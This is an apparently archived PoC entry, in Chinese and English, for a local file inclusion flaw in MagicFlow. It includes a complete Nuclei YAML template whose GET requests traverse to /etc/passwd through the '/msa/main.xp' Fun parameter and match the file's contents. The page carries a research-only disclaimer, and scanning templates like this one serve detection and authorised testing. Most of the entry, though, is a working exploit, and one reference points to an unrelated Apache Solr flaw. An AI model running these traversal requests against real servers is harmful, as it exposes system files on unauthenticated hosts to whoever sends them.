---
title: 'magicflow-lfi: MagicFlow - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: magicflow
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/magicflow-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Azekli0-cfciP702L_OJ0TOGVjO9sCtziYfdvVGoRvqFkZs2BMnrK0p3Os0eUpD5eMrqouseYH7N5rixc9rQJQcceg
references:
- https://github.com/0day404/vulnerability-poc
- https://github.com/SleepingBag945/dddd
- https://github.com/Apibug/SecPost
- https://github.com/SleepingBag945/dddd/releases
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://vuls.vercel.app/PeiQi/wiki/webserver/Apache/Apache%20Solr%20JMX%E6%9C%8D%E5%8A%A1%20RCE%20CVE-2019-12409/
- https://www.scribd.com/document/750003702/nykaa
---

# magicflow-lfi: MagicFlow - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Azekli0-cfciP702L_OJ0TOGVjO9sCtziYfdvVGoRvqFkZs2BMnrK0p3Os0eUpD5eMrqouseYH7N5rixc9rQJQcceg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：magicflow
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MagicFlow is susceptible to local file inclusion vulnerabilities because it allows remote unauthenticated users to access locally stored files on the server and return their content via the '/msa/main.xp' endpoint and the 'Fun' parameter.

## PoC

```yaml
id: magicflow-lfi

info:
  name: MagicFlow - Local File Inclusion
  author: gy741
  severity: high
  description: |
    MagicFlow is susceptible to local file inclusion vulnerabilities because it allows remote unauthenticated users to access locally stored files on the server and return their content via the '/msa/main.xp' endpoint and the 'Fun' parameter.
  reference:
    - https://www.seebug.org/vuldb/ssvid-89258
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: magicflow,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/msa/main.xp?Fun=msaDataCenetrDownLoadMore+delflag=1+downLoadFileName=msagroup.txt+downLoadFile=../../../../../../etc/passwd"
      - "{{BaseURL}}/msa/../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e97e0439117dda1469afa2cd880f39f1960465d5c2b945d26b3d26868f61cdd2022072956684a8b06e9598896195d1d8d2c10f75d7675dba1301a2dac8334dc91d9b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_magicflow-lfi-magicflow-local-file-inclusion.yaml`](../../pocs/2025/2025_magicflow-lfi-magicflow-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/magicflow-lfi.yaml
- https://github.com/0day404/vulnerability-poc
- https://github.com/SleepingBag945/dddd
- https://github.com/Apibug/SecPost
- https://github.com/SleepingBag945/dddd/releases
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://vuls.vercel.app/PeiQi/wiki/webserver/Apache/Apache%20Solr%20JMX%E6%9C%8D%E5%8A%A1%20RCE%20CVE-2019-12409/
- https://www.scribd.com/document/750003702/nykaa
